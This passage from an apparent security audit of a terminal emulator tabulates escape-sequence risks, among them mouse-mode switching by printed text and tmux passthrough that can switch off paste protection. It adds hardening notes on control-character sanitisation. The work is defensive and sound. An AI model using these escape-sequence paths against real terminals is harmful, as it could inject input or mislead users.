| Mouse, focus, paste, alternate screen modes | emulator; mouse modes also through `terminalSelection.ts` 217–249 | — | text printed by `cat` can switch on mouse reports, which then appear as junk at the prompt |
| tmux passthrough (`DCS tmux;`) | tmux, switched on in `tmux_local.rs` ~699–705 | — | any row above reaches the outer terminal; can switch off its paste protection (**F11-5**) |
| Bell | `TerminalView.tsx` 1388 | — | a wrong "wants attention" hint |
| Modes and colours kept for replay | `replay_trim.rs` | **none** | **F11-3** |

**Result.** No reply can carry attacker text or a newline into a shell. A flood of queries can fill the pane's own input queue, which is capped at 8 MiB (`terminalInput.ts` 5).

### Hardening notes added

10. `sanitizeAgentMessage` (`shared/agentComposer.ts`) keeps the characters U+0080 to U+009F; the backend's `sanitize_message` drops them. Make them the same.
11. The two monitor points above: newlines in the remote script, time limits for `nvidia-smi` and `ioreg`.
